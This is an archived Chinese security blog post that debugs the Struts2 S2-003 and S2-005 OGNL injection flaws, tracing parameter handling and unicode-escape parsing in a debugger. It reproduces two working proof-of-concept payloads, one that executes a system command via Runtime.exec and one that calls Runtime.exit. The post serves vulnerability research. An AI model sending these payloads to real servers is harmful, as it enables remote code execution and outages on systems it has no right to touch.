---
title: Struts2漏洞调试笔记[S2-003、S2-005]
author: meizjm3i
blog_name: 梅子酒の笔记本
blog_url: https://meizjm3i.github.io/
source_url: https://meizjm3i.github.io/2019/02/01/Struts2%E6%BC%8F%E6%B4%9E%E8%B0%83%E8%AF%95%E7%AC%94%E8%AE%B0-S2-003%E3%80%81S2-005
published_at: '2019-02-01'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: '因为影响版本包括了S2-001的范围，因此我继续使用Struts2.0.1的包。 将Struts2的struts2-showcase-2.0.1.war放到Tomcat下的webapps文件夹，便完成了环境搭建，运行后，访问链接:
  选取网上常见的POC作调试用: 从官网的S2-003公告分析，触发点位于Paramete...'
license: 版权归原作者所有
content_hash: sha256:0196fbccac7d5034e7d0b84f0d24e2bdcf12779954ec837b7fd51f296c419dd0
---

> **原文标题**：Struts2漏洞调试笔记[S2-003、S2-005]
> **作者 / 博客**：meizjm3i（[梅子酒の笔记本](https://meizjm3i.github.io/)）
> **原文链接**：<https://meizjm3i.github.io/2019/02/01/Struts2%E6%BC%8F%E6%B4%9E%E8%B0%83%E8%AF%95%E7%AC%94%E8%AE%B0-S2-003%E3%80%81S2-005>
> **发布日期**：2019-02-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 环境搭建

因为影响版本包括了S2-001的范围，因此我继续使用Struts2.0.1的包。

将Struts2的struts2-showcase-2.0.1.war放到Tomcat下的webapps文件夹，便完成了环境搭建，运行后，访问链接:

> <http://localhost:8080/struts2-showcase-2.0.1/showcase.action>

## 调试分析

选取网上常见的POC作调试用:

```
('\u0023context[\'xwork.MethodAccessor.denyMethodExecution\']\u003dfalse')(bla)(bla)&('\u0023_memberAccess.excludeProperties\u003d@java.util.Collections@EMPTY_SET')(kxlzx)(kxlzx)&('\u0023mycmd\u003d\'ipconfig\'')(bla)(bla)&('\u0023myret\u003d@java.lang.Runtime@getRuntime().exec(\u0023mycmd)')(bla)(bla)&(A)(('\u0023mydat\u003dnew\40java.io.DataInputStream(\u0023myret.getInputStream())')(bla))&(B)(('\u0023myres\u003dnew\40byte[51020]')(bla))&(C)(('\u0023mydat.readFully(\u0023myres)')(bla))&(D)(('\u0023mystr\u003dnew\40java.lang.String(\u0023myres)')(bla))&('\u0023myout\u003d@org.apache.struts2.ServletActionContext@getResponse()')(bla)(bla)&(E)(('\u0023myout.getWriter().println(\u0023mystr)')(bla))
```

从官网的[S2-003公告](https://cwiki.apache.org/confluence/display/WW/S2-003)分析，触发点位于`ParametersInterceptor`，注意调试showcase要先把断点位置打好，否则会出现调试不出现源码的情况。

![](./images/01.webp)

`step over`到`getValueStack()`断点位置，看一下变量情况:

![](./images/02.webp)

`parameters`正常赋值，`step into`进入`setParameters()`:

![](./images/03.webp)

经过循环取值后，会依次处理传入的参数:

![](./images/04.webp)

`entry`被赋值后，进阶着便赋值给了`name`，而接下来则会对`name`进行格式校验，跟入`acceptableName`:

![](./images/05.webp)

此处会检验是否存在`=`,`,`,`#`,`:`这些符号，存在的话便返回`-1`，而`-1`则无法继续执行接下来的语句。

在109行调用`setValue()`:

```java
try {
    stack.setValue(name, value);
} catch (RuntimeException var14) {
    Boolean devMode = (Boolean)stack.getContext().get("__devMode");
    if (devMode != null && devMode) {
        String developerNotification = LocalizedTextUtil.findText(ParametersInterceptor.class, "webwork.messages.devmode.notification", ActionContext.getContext().getLocale(), "Developer Notification (set webwork.devMode to false to disable this message):\n{0}", new Object[]{var14.getMessage()});
        LOG.error(developerNotification);
        if (action instanceof ValidationAware) {
            ((ValidationAware)action).addActionMessage(developerNotification);
        }
    } else {
        LOG.error("ParametersInterceptor - [setParameters]: Unexpected Exception catched: " + var14.getMessage());
    }
}
```

步入`setValue()`:

```java
public void setValue(String expr, Object value) {
    this.setValue(expr, value, this.isDevModeEnabled());
}
```

继续步入`setValue`:

![](./images/06.webp)

步入第110行处的`OgnlUtil.setValue(expr, context, this.root, value)`:

![](./images/07.webp)

步入`compile`:

![](./images/08.webp)

进入`Ognl.parseExpression(express)`:

![](./images/09.webp)

![](./images/10.webp)

`expression`函数中的逻辑主要为进行字符处理，而`\u0023`转变为`#`则在它调用`readChar()`函数进行处理时完成，当遇到`\`与`u`时，将后续的数字处理为十六进制:

![](./images/11.webp)

![](./images/12.webp)

![](./images/13.webp)

从`Variables`中可以看到，已经完成了`\u0023`到`#`的转变.下图为完成字符处理后，返回`compile`的结果:

![](./images/14.webp)

以上语句最终在`evaluateGetValueBody`函数中进行执行:

```java
protected Object evaluateGetValueBody(OgnlContext context, Object source) throws OgnlException {
    context.setCurrentObject(source);
    context.setCurrentNode(this);
    if (!this.constantValueCalculated) {
        this.constantValueCalculated = true;
        this.hasConstantValue = this.isConstant(context);
        if (this.hasConstantValue) {
            this.constantValue = this.getValueBody(context, source);
        }
    }

    return this.hasConstantValue ? this.constantValue : this.getValueBody(context, source);
}
```

## 延伸至S2-005

在出现S2-003后，官方采用的修补方法为:

![](./images/15.webp)

正如公告所说的，这不是一个很好的解决方式，因此也直接导致了S2-005的产生，仅需要对`allowStaticMethodAccess`及`denyMethodExecution`属性重新进行设置即可重新利用上下文.

```
('\u0023_memberAccess[\'allowStaticMethodAccess\']')(meh)=true&(aaa)(('\u0023context[\'xwork.MethodAccessor.denyMethodExecution\']\u003d\u0023foo')(\u0023foo\u003dnew%20java.lang.Boolean("false")))&(asdf)(('\u0023rt.exit(1)')(\u0023rt\u003d@java.lang.Runtime@getRuntime()))=1
```

而对于S2-005，官方则直接建议升级至Struts 2.2.1:

![](./images/16.webp)
